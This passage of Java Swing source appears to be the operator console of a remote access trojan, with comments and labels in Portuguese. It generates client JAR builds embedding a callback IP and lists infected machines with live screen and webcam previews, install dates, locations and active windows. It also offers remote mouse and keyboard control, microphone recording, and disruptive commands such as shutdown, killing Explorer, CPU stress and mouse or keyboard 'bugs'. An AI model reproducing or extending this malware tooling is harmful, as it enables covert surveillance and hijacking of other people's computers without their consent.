            } catch (NumberFormatException e) {
                log("ID inválido: " + selection);
                return;
            }
        }
        ConnectServer.handleCommand(command);
        commandField.setText("");
    }

    private void setupButtonActions() {
        sendButton.addActionListener(e -> sendCommand());
        commandField.addActionListener(e -> sendCommand());
        listButton.addActionListener(e -> ConnectServer.handleCommand("list"));
        helpButton.addActionListener(e -> ConnectServer.handleCommand("help"));
        controlButton.addActionListener(e -> remoteControlPanel());
        createBuildButton.addActionListener(e -> {
            String detectedIP = Connect.getLocalNetworkIP();
            String userInput = JOptionPane.showInputDialog(this, "IP de conexão (vazio = " + detectedIP + ")", "IP", JOptionPane.PLAIN_MESSAGE);
            String selected = userInput != null && !userInput.trim().isEmpty() ? userInput.trim() : detectedIP;
            String fileName = ClientFileComponents.getFileName();
            if (fileName.isEmpty()) {
                Connect.saveJar(new File("target/Connect.jar"), selected);
            } else {
                Connect.saveJar(new File(fileName), selected);
            }
            JOptionPane.showMessageDialog(this, "Build para " + selected + ":" + Connect.PORT + " criada!", "Sucesso", JOptionPane.INFORMATION_MESSAGE);
            try {
                Desktop.getDesktop().open(new File("connect"));
            } catch (Exception ex) {
                ConnectServer.msg("Erro ao abrir pasta!");
            }
        });
        fpsButton.addActionListener(e -> {
            String userInput = JOptionPane.showInputDialog(this, "FPS:", "FPS", JOptionPane.PLAIN_MESSAGE);
            if (userInput != null && !userInput.trim().isEmpty()) ConnectServer.handleCommand("fps " + userInput);
        });
        folderButton.addActionListener(e -> {
            try {
                Desktop.getDesktop().open(new File("connect"));
                ConnectServer.msg("Pasta aberta!");
            } catch (Exception ex) {
                ConnectServer.msg("Erro ao abrir pasta!");
            }
        });
        clearButton.addActionListener(e -> {
            logsArea.setText("Servidor iniciado na porta " + Connect.PORT + "\n");
        });
        matrixButton.addActionListener(e -> toggleMatrix());
        qualityButton.addActionListener(e -> {
            boolean isPng = qualityButton.getText().contains("PNG");
            qualityButton.setText(isPng ? "Qualidade (JPG)" : "Qualidade (PNG)");
            ConnectServer.handleCommand("quality");
        });
        clientCombo.addItemListener(e -> {
            if (e.getStateChange() == ItemEvent.SELECTED) {
                String it = (String) e.getItem();
                ConnectServer.msg("Cliente selecionado: " +
                        (it.equalsIgnoreCase("Todos") || it.equalsIgnoreCase("Nenhum")
                                ? it : ConnectServer.CLIENTS.get(Integer.parseInt(it)).getClientInfo()));
            }
        });
    }

    // ==================== SINGLETON / LOG ====================

    public static void showGUI() {
        if (instance == null) instance = new ServerGUI();
        instance.setVisible(true);
    }

    public void clearLogs() {
        logsArea.setText("Servidor iniciado na porta " + Connect.PORT + "\n");
    }

    private static final int MAX_LOG_LINES = 5000;

    public static void log(String message) {
        if (instance != null) {
            instance.logsArea.append(message + "\n");
            try {
                int lines = instance.logsArea.getLineCount();
                if (lines > MAX_LOG_LINES) {
                    int end = instance.logsArea.getLineStartOffset(lines - MAX_LOG_LINES);
                    instance.logsArea.replaceRange(null, 0, end);
                }
            } catch (Exception ignored) {
            }
            instance.logsArea.setCaretPosition(instance.logsArea.getDocument().getLength());
            instance.addActivity(message);
        }
        Connect.log(message);
    }

    public static String getLogsText() {
        if (instance != null) {
            return instance.logsArea.getText();
        }
        return "";
    }

    private void addActivity(String message) {
        if (activityPanel == null) return;
        String time = new SimpleDateFormat("HH:mm:ss").format(new Date());

        Color msgColor = TEXT_MUTED;
        if (message.contains("Conexão") && message.contains("estabelecida")) msgColor = NEON_GREEN;
        else if (message.contains("desconectado")) msgColor = NEON_RED;
        else if (message.contains("Recebendo")) msgColor = NEON_CYAN;
        else if (message.contains("Erro") || message.contains("erro")) msgColor = NEON_RED;
        else if (message.contains("Enviando")) msgColor = NEON_PURPLE;

        JLabel timeLabel = new JLabel("[" + time + "] ");
        timeLabel.setFont(new Font("Consolas", Font.BOLD, 11));
        timeLabel.setForeground(new Color(NEON.getRed(), NEON.getGreen(), NEON.getBlue(), 150));

        String truncMsg = message.length() > 120 ? message.substring(0, 120) + "..." : message;
        JLabel msgLabel = new JLabel(truncMsg);
        msgLabel.setFont(new Font("Consolas", Font.PLAIN, 11));
        msgLabel.setForeground(msgColor);

        JPanel row = new JPanel(new FlowLayout(FlowLayout.LEFT, 2, 1));
        row.setOpaque(false);
        row.setMaximumSize(new Dimension(Integer.MAX_VALUE, 20));
        row.add(timeLabel);
        row.add(msgLabel);

        SwingUtilities.invokeLater(() -> {
            activityPanel.add(row);
            if (activityPanel.getComponentCount() > 200) {
                activityPanel.remove(0);
            }
            activityPanel.revalidate();
            activityPanel.repaint();
        });
    }

    // ==================== CLIENTS ====================

    public static void addClient(String clientId) {
        if (instance != null) {
            instance.clientCombo.addItem(clientId);
            instance.updateTitle();
        }
    }

    public static void removeClient(String clientId) {
        if (instance != null) {
            instance.clientCombo.removeItem(clientId);
            instance.updateTitle();
        }
    }

    private void updateTitle() {
        int size = ConnectServer.CLIENTS.size();
        String pl = size == 1 ? "" : "s";
        setTitle(Connect.NAME + " v" + Connect.VERSION + " | " + size + " Cliente" + pl + " | ▲ " + df(upload) + " kbps | ▼ " + df(download) + " kbps");
    }

    // ==================== TABLE ====================

    public static void updateClientTable(final String uniqueId, final BufferedImage screenPreview, final BufferedImage webcamPreview,
                                         final String clientName, final String ip, final String installDate, final String location, final String os,
                                         final int webcams, final int monitors, final long ping, final String activeWindow) {
        if (clientTableModel == null) return;
        final ImageIcon screen = screenPreview != null ? new ImageIcon(screenPreview.getScaledInstance(80, 60, Image.SCALE_SMOOTH)) : null;
        final ImageIcon webcam = webcamPreview != null ? new ImageIcon(webcamPreview.getScaledInstance(80, 60, Image.SCALE_SMOOTH)) : null;
        SwingUtilities.invokeLater(new Runnable() {
            @Override
            public void run() {
                Object[] rowData = {screen, webcam, clientName, ip, installDate, location, os, monitors + " / " + webcams, ping + "ms", activeWindow};
                if (clientRowMap.containsKey(uniqueId)) {
                    int rowIndex = clientRowMap.get(uniqueId);
                    if (rowIndex < clientTableModel.getRowCount()) {
                        for (int i = 0; i < rowData.length; i++)
                            if (rowData[i] != null) clientTableModel.setValueAt(rowData[i], rowIndex, i);
                    }
                } else {
                    clientTableModel.addRow(rowData);
                    clientRowMap.put(uniqueId, clientTableModel.getRowCount() - 1);
                }
            }
        });
    }

    public static void addClientToTable(final String uniqueId, final BufferedImage screenPreview, final BufferedImage webcamPreview,
                                        final String clientName, final String ip, final String installDate, final String location, final String os,
                                        final int webcams, final int monitors, final long ping, final String activeWindow) {
        SwingUtilities.invokeLater(new Runnable() {
            @Override
            public void run() {
                if (clientRowMap.containsKey(uniqueId)) return;
                ImageIcon screen = (screenPreview != null)
                        ? new ImageIcon(screenPreview.getScaledInstance(80, 60, Image.SCALE_SMOOTH))
                        : new ImageIcon(new BufferedImage(80, 60, BufferedImage.TYPE_INT_RGB));
                ImageIcon webcam = (webcamPreview != null)
                        ? new ImageIcon(webcamPreview.getScaledInstance(80, 60, Image.SCALE_SMOOTH))
                        : new ImageIcon(new BufferedImage(80, 60, BufferedImage.TYPE_INT_RGB));
                clientTableModel.addRow(new Object[]{screen, webcam, clientName, ip, installDate, location, os, monitors + " / " + webcams, ping + "ms", activeWindow});
                clientRowMap.put(uniqueId, clientTableModel.getRowCount() - 1);
            }
        });
    }

    public static void removeClientFromTable(final String uniqueId) {
        SwingUtilities.invokeLater(new Runnable() {
            @Override
            public void run() {
                if (!clientRowMap.containsKey(uniqueId)) return;
                int rowIndex = clientRowMap.remove(uniqueId);
                if (rowIndex < clientTableModel.getRowCount()) {
                    clientTableModel.removeRow(rowIndex);
                }
                Map<String, Integer> tempMap = new HashMap<>();
                for (Map.Entry<String, Integer> entry : clientRowMap.entrySet()) {
                    int oldIndex = entry.getValue();
                    tempMap.put(entry.getKey(), oldIndex > rowIndex ? oldIndex - 1 : oldIndex);
                }
                clientRowMap.clear();
                clientRowMap.putAll(tempMap);
            }
        });
    }

    public static void toggleColor(JButton button, boolean enabled) {
        if (button == null) return;
        button.putClientProperty("TOGGLE_STATE", enabled ? "ON" : "OFF");
        button.setForeground(Color.WHITE);
        button.repaint();
    }

    // ==================== NETWORK MONITOR ====================

    public void monitorTraffic() {
        long previousSent = 0, previousReceived = 0;
        for (; ; ) {
            try {
                Thread.sleep(1000);
                long currentSent = ConnectServer.BYTES_SENT.get();
                long currentReceived = ConnectServer.BYTES_RECEIVED.get();
                long sentRate = currentSent - previousSent;
                long receivedRate = currentReceived - previousReceived;
                upload = ((sentRate * 8) / 1024.0);
                download = ((receivedRate * 8) / 1024.0);
                totalBytesSent = currentSent;
                totalBytesReceived = currentReceived;
                previousSent = currentSent;
                previousReceived = currentReceived;

                long uptimeMs = System.currentTimeMillis() - serverStartTime;
                String uptimeStr = formatUptime(uptimeMs);

                SwingUtilities.invokeLater(() -> {
                    updateTitle();
                    statusBar.setText("▲ " + df(upload) + " kbps  |  ▼ " + df(download) + " kbps  |  Clientes: " +
                            ConnectServer.CLIENTS.size() + "  |  Uptime: " + uptimeStr);
                    if (dashClientCount != null) {
                        dashClientCount.setText(String.valueOf(ConnectServer.CLIENTS.size()));
                        dashUptime.setText(uptimeStr);
                        dashUpload.setText(df(upload) + " kbps");
                        dashDownload.setText(df(download) + " kbps");
                        dashTotalUp.setText(formatBytes(totalBytesSent));
                        dashTotalDown.setText(formatBytes(totalBytesReceived));
                    }
                });
            } catch (InterruptedException e) {
                break;
            }
        }
    }

    private String formatUptime(long ms) {
        long secs = ms / 1000;
        long h = secs / 3600;
        long m = (secs % 3600) / 60;
        long s = secs % 60;
        return String.format("%02d:%02d:%02d", h, m, s);
    }

    private String formatBytes(long bytes) {
        if (bytes < 1024) return bytes + " B";
        if (bytes < 1024 * 1024) return df(bytes / 1024.0) + " KB";
        if (bytes < 1024L * 1024 * 1024) return df(bytes / (1024.0 * 1024)) + " MB";
        return df(bytes / (1024.0 * 1024 * 1024)) + " GB";
    }

    private String df(double v) {
        return new DecimalFormat("#.##").format(v);
    }

    // ==================== AUTOCOMPLETE ====================

    private void setupAutocomplete() {
        suggestionsList.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
        suggestionsList.setFont(new Font("Consolas", Font.PLAIN, 13));
        suggestionsList.setBackground(new Color(22, 27, 34));
        suggestionsList.setForeground(TEXT_MAIN);
        suggestionsList.addMouseListener(new MouseAdapter() {
            @Override
            public void mouseClicked(MouseEvent e) {
                if (e.getClickCount() == 2) applySelectedSuggestion();
            }
        });
        JScrollPane scrollSuggestions = new JScrollPane(suggestionsList);
        scrollSuggestions.setPreferredSize(new Dimension(200, 140));
        scrollSuggestions.setBorder(new LineBorder(BORDER_COLOR, 1));
        popupSuggestions.add(scrollSuggestions);

        commandField.getDocument().addDocumentListener(new DocumentListener() {
            @Override
            public void insertUpdate(DocumentEvent e) {
                if (AUTOCOMPLETE) updateSuggestions();
            }

            @Override
            public void removeUpdate(DocumentEvent e) {
                if (AUTOCOMPLETE) updateSuggestions();
            }

            @Override
            public void changedUpdate(DocumentEvent e) {
            }
        });

        commandField.addKeyListener(new KeyAdapter() {
            @Override
            public void keyPressed(KeyEvent e) {
                if (popupSuggestions.isVisible()) {
                    int idx = suggestionsList.getSelectedIndex();
                    if (e.getKeyCode() == KeyEvent.VK_DOWN && idx < suggestionsModel.size() - 1) {
                        suggestionsList.setSelectedIndex(idx + 1);
                        suggestionsList.ensureIndexIsVisible(idx + 1);
                    } else if (e.getKeyCode() == KeyEvent.VK_UP && idx > 0) {
                        suggestionsList.setSelectedIndex(idx - 1);
                        suggestionsList.ensureIndexIsVisible(idx - 1);
                    } else if (e.getKeyCode() == KeyEvent.VK_ENTER) {
                        applySelectedSuggestion();
                        e.consume();
                    }
                }
            }
        });
    }

    private void updateSuggestions() {
        if (!autoCompleteEnabled) {
            popupSuggestions.setVisible(false);
            return;
        }
        String typed = commandField.getText().trim();
        suggestionsModel.clear();
        if (typed.isEmpty()) {
            popupSuggestions.setVisible(false);
            return;
        }
        for (String cmd : ALL_COMMANDS) {
            if (cmd.toLowerCase().startsWith(typed.toLowerCase())) suggestionsModel.addElement(cmd);
        }
        if (suggestionsModel.isEmpty()) {
            popupSuggestions.setVisible(false);
            return;
        }
        popupSuggestions.show(commandField, 0, commandField.getHeight());
        commandField.requestFocusInWindow();
        suggestionsList.setSelectedIndex(0);
    }

    private void applySelectedSuggestion() {
        String selectedValue = suggestionsList.getSelectedValue();
        if (selectedValue != null) commandField.setText(selectedValue);
        popupSuggestions.setVisible(false);
        commandField.requestFocusInWindow();
    }

    public void setAutoCompleteEnabled(boolean enabled) {
        this.autoCompleteEnabled = enabled;
        if (!enabled) popupSuggestions.setVisible(false);
    }

    // ==================== CONTROL PANELS ====================

    public JFrame remoteControlPanel() {
        applyDarkNimbus();
        if (CONTROL_FRAME != null) CONTROL_FRAME.dispose();
        CONTROL_FRAME = new JFrame("Controle Remoto");
        CONTROL_FRAME.setDefaultCloseOperation(JFrame.DISPOSE_ON_CLOSE);
        try {
            CONTROL_FRAME.setIconImage(new ImageIcon(getClass().getResource("/eye.png")).getImage());
        } catch (Exception ignored) {
        }
        JPanel panel = new CardPanel("Controle Remoto");
        panel.setLayout(new FlowLayout(FlowLayout.CENTER, 14, 14));
        CONTROL = createButton("Controle Remoto");
        toggleColor(CONTROL, ServerControlComponents.CONTROL);
        CONTROL.addActionListener(e -> ConnectServer.handleCommand("control"));
        panel.add(CONTROL);
        MOUSE_MOVE = createButton("Mover Mouse");
        toggleColor(MOUSE_MOVE, ServerControlComponents.MOUSE_MOVE);
        MOUSE_MOVE.addActionListener(e -> ConnectServer.handleCommand("mousemove"));
        panel.add(MOUSE_MOVE);
        MOUSE_MOVE_CLICK = createButton("Auto Mover");
        toggleColor(MOUSE_MOVE_CLICK, ServerControlComponents.MOUSE_MOVE_CLICK);
        MOUSE_MOVE_CLICK.addActionListener(e -> ConnectServer.handleCommand("mousemoveclick"));
        panel.add(MOUSE_MOVE_CLICK);
        MOUSE = createButton("Mouse");
        toggleColor(MOUSE, ServerControlComponents.MOUSE);
        MOUSE.addActionListener(e -> ConnectServer.handleCommand("mouse"));
        panel.add(MOUSE);
        KEYBOARD = createButton("Teclado");
        toggleColor(KEYBOARD, ServerControlComponents.KEYBOARD);
        KEYBOARD.addActionListener(e -> ConnectServer.handleCommand("keyboard"));
        panel.add(KEYBOARD);
        CONTROL_FRAME.setContentPane(panel);
        CONTROL_FRAME.pack();
        CONTROL_FRAME.setLocationRelativeTo(null);
        SwingUtilities.updateComponentTreeUI(CONTROL_FRAME);
        CONTROL_FRAME.setVisible(true);
        return CONTROL_FRAME;
    }

    public JFrame audioControlPanel() {
        applyDarkNimbus();
        if (AUDIO_CONTROL != null) AUDIO_CONTROL.dispose();
        AUDIO_CONTROL = new JFrame("Controles de Voz");
        AUDIO_CONTROL.setDefaultCloseOperation(JFrame.DISPOSE_ON_CLOSE);
        try {
            AUDIO_CONTROL.setIconImage(new ImageIcon(getClass().getResource("/eye.png")).getImage());
        } catch (Exception ignored) {
        }
        JPanel panel = new CardPanel("Áudio / Voz");
        panel.setLayout(new FlowLayout(FlowLayout.CENTER, 14, 14));
        JButton record = createButton("Gravar Áudio");
        configInputButton(record, "Gravar Áudio", "audio", "Segundos:", null);
        panel.add(record);
        AUDIO_USER = createButton("Áudio");
        toggleColor(AUDIO_USER, ServerAudioComponents.AUDIO_USER);
        AUDIO_USER.addActionListener(e -> ConnectServer.handleCommand("audio receive"));
        panel.add(AUDIO_USER);
        AUDIO_SERVER = createButton("Microfone");
        toggleColor(AUDIO_SERVER, ServerAudioComponents.AUDIO_SERVER);
        AUDIO_SERVER.addActionListener(e -> ConnectServer.handleCommand("audio send"));
        panel.add(AUDIO_SERVER);
        JButton gcButton = createButton("Liberar Memória");
        gcButton.addActionListener(e -> sendDirectCommand("gc"));
        panel.add(gcButton);
        AUDIO_CONTROL.setContentPane(panel);
        AUDIO_CONTROL.pack();
        AUDIO_CONTROL.setLocationRelativeTo(null);
        SwingUtilities.updateComponentTreeUI(AUDIO_CONTROL);
        AUDIO_CONTROL.setVisible(true);
        return AUDIO_CONTROL;
    }

    public JFrame functionsControlPanel() {
        applyDarkNimbus();
        JFrame frame = new JFrame("Painel de Funções");
        frame.setDefaultCloseOperation(JFrame.DISPOSE_ON_CLOSE);
        try {
            frame.setIconImage(new ImageIcon(getClass().getResource("/eye.png")).getImage());
        } catch (Exception ignored) {
        }
        JPanel panel = new CardPanel("Funções");
        panel.setLayout(new GridLayout(0, 5, 12, 12));
        panel.setBorder(new EmptyBorder(16, 16, 16, 16));
        panel.add(createActionBtn("Desligar", "functions shutdown"));
        panel.add(createActionBtn("Reiniciar", "functions restart"));
        panel.add(createActionBtn("Logoff", "functions logoff"));
        panel.add(createActionBtn("Liberar Memória", "gc"));
        panel.add(createActionBtn("Área de Trabalho", "functions desktop"));
        panel.add(createActionBtn("Abrir Explorer", "functions explorer"));
        panel.add(createActionBtn("Matar Explorer", "functions killexplorer"));
        panel.add(createActionBtn("Stress", "functions stress"));
        panel.add(createActionBtn("Beep", "functions beep"));
        panel.add(createActionBtn("Bug de Mouse", "functions mousebug"));
        panel.add(createActionBtn("Bug de Teclado", "functions keyboardbug"));
        panel.add(createActionBtn("Rickroll", "functions rickroll"));
        frame.setContentPane(panel);
        frame.pack();
        frame.setLocationRelativeTo(null);
        SwingUtilities.updateComponentTreeUI(frame);
        frame.setVisible(true);
        return frame;
    }

    // ==================== CLIPBOARD ====================

    private void copyToClipboard(String text) {
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new StringSelection(text), null);
    }

    private void copyImageToClipboard(Image image) {
        Transferable t = new Transferable() {
            @Override
            public DataFlavor[] getTransferDataFlavors() {
                return new DataFlavor[]{DataFlavor.imageFlavor};
            }

            @Override
            public boolean isDataFlavorSupported(DataFlavor f) {
                return DataFlavor.imageFlavor.equals(f);
            }

            @Override
            public Object getTransferData(DataFlavor f) throws UnsupportedFlavorException {
                if (isDataFlavorSupported(f)) return image;
                throw new UnsupportedFlavorException(f);
            }
        };
        Toolkit.getDefaultToolkit().getSystemClipboard().setContents(t, null);
    }

    // ==================== MATRIX ====================

    private JComponent wrapWithMatrix(JComponent base) {
        matrixUI = new MatrixRainLayerUI();
        matrixLayer = new JLayer<>(base, matrixUI);
        matrixUI.setMatrixEnabled(false);
        getRootPane().getInputMap(JComponent.WHEN_IN_FOCUSED_WINDOW).put(KeyStroke.getKeyStroke("F12"), "toggleMatrix");
        getRootPane().getActionMap().put("toggleMatrix", new AbstractAction() {
            @Override
            public void actionPerformed(ActionEvent e) {
                toggleMatrix();
            }
        });
        return matrixLayer;
    }

    private boolean toggleMatrix() {
        if (matrixUI == null) return false;
        matrixUI.setMatrixEnabled(!matrixUI.isMatrixEnabled());
        if (matrixLayer != null) matrixLayer.repaint();
        return matrixUI.isMatrixEnabled();
    }

    // ==================== INNER CLASSES ====================

    private static class GradientPanel extends JPanel {
        private final Color c1, c2;

        public GradientPanel(Color c1, Color c2) {
            this.c1 = c1;
            this.c2 = c2;
            setOpaque(false);
        }

        @Override
        protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setPaint(new GradientPaint(0, 0, c1, 0, getHeight(), c2));
            g2.fillRect(0, 0, getWidth(), getHeight());
            g2.dispose();
            super.paintComponent(g);
        }
    }

    private static class CardPanel extends JPanel {
        public CardPanel(String title) {
            setOpaque(false);
            setBorder(new CompoundBorder(
                    new TitledBorder(new LineBorder(BORDER_COLOR, 1, true), title,
                            TitledBorder.LEFT, TitledBorder.TOP,
                            new Font("Consolas", Font.BOLD, 12), NEON),
                    new EmptyBorder(10, 10, 10, 10)
            ));
        }

        @Override
        protected void paintComponent(Graphics g) {
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_ANTIALIASING, RenderingHints.VALUE_ANTIALIAS_ON);
            g2.setPaint(new GradientPaint(0, 0, CARD_BG, 0, getHeight(), CARD_BG_2));
            g2.fillRoundRect(4, 8, getWidth() - 8, getHeight() - 12, 12, 12);
            g2.dispose();
            super.paintComponent(g);
        }
    }

    private static class GridCard extends CardPanel {
        public GridCard(String title, int rows, int cols) {
            super(title);
            setLayout(new GridLayout(rows, cols, 8, 8));
        }
    }

    private static class MatrixRainLayerUI extends LayerUI<JComponent> implements ActionListener {
        private final Timer timer = new Timer(40, this);
        private boolean enabled = true;
        private final int fontSize = 16;
        private final Font font = new Font("Consolas", Font.PLAIN, fontSize);
        private final Color headColor = new Color(200, 230, 255);
        private final Color neon = NEON;
        private int cols = 0, w = 0, h = 0;
        private float[] headY;
        private float[] speed;
        private int[] trail;
        private final Random rnd = new Random();
        private final String charset = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZアイウエオカキクケコサシスセソ";

        @Override
        public void installUI(JComponent c) {
            super.installUI(c);
            timer.start();
        }

        @Override
        public void uninstallUI(JComponent c) {
            timer.stop();
            super.uninstallUI(c);
        }

        public void setMatrixEnabled(boolean on) {
            this.enabled = on;
        }

        public boolean isMatrixEnabled() {
            return enabled;
        }

        @Override
        public void paint(Graphics g, JComponent c) {
            super.paint(g, c);
            if (!enabled) return;
            Graphics2D g2 = (Graphics2D) g.create();
            g2.setRenderingHint(RenderingHints.KEY_TEXT_ANTIALIASING, RenderingHints.VALUE_TEXT_ANTIALIAS_ON);
            if (c.getWidth() != w || c.getHeight() != h) {
                w = c.getWidth();
                h = c.getHeight();
                cols = Math.max(1, (int) Math.ceil(w / (double) fontSize));
                headY = new float[cols];
                speed = new float[cols];
                trail = new int[cols];
                for (int i = 0; i < cols; i++) {
                    resetColumn(i, true);
                    headY[i] = rnd.nextInt(h + 200);
                }
            }
            g2.setFont(font);
            for (int i = 0; i < cols; i++) {
                float x = i * (float) fontSize;
                float yHead = headY[i];
                if (yHead >= -fontSize && yHead <= h + fontSize) {
                    g2.setColor(headColor);
                    drawChar(g2, x, yHead);
                }
                for (int j = 1; j <= trail[i]; j++) {
                    float y = yHead - j * (float) fontSize;
                    if (y < -fontSize) break;
                    if (y > h + fontSize) continue;
                    float alpha = (1f - (j / (float) trail[i]));
                    alpha = alpha * alpha * 0.75f;
                    g2.setColor(new Color(neon.getRed(), neon.getGreen(), neon.getBlue(), Math.min(255, Math.max(0, (int) (alpha * 255)))));
                    drawChar(g2, x, y);
                }
            }
            g2.dispose();
        }

        private void drawChar(Graphics2D g2, float x, float y) {
            g2.drawString(String.valueOf(charset.charAt(rnd.nextInt(charset.length()))), x, y + fontSize);
        }

        @Override
        public void actionPerformed(ActionEvent e) {
            if (!enabled || headY == null) return;
            for (int i = 0; i < cols; i++) {
                headY[i] += speed[i];
                if (headY[i] - trail[i] * fontSize > h + fontSize) resetColumn(i, false);
            }
            firePropertyChange("tick", 0, 1);
        }

        private void resetColumn(int i, boolean first) {
            speed[i] = 2f + rnd.nextFloat() * 4f;
            trail[i] = 8 + rnd.nextInt(20);
            if (!first) headY[i] = -rnd.nextInt(200);
        }

        @Override
        public void applyPropertyChange(PropertyChangeEvent pce, JLayer<? extends JComponent> l) {
            if ("tick".equals(pce.getPropertyName())) l.repaint();
        }
    }
}
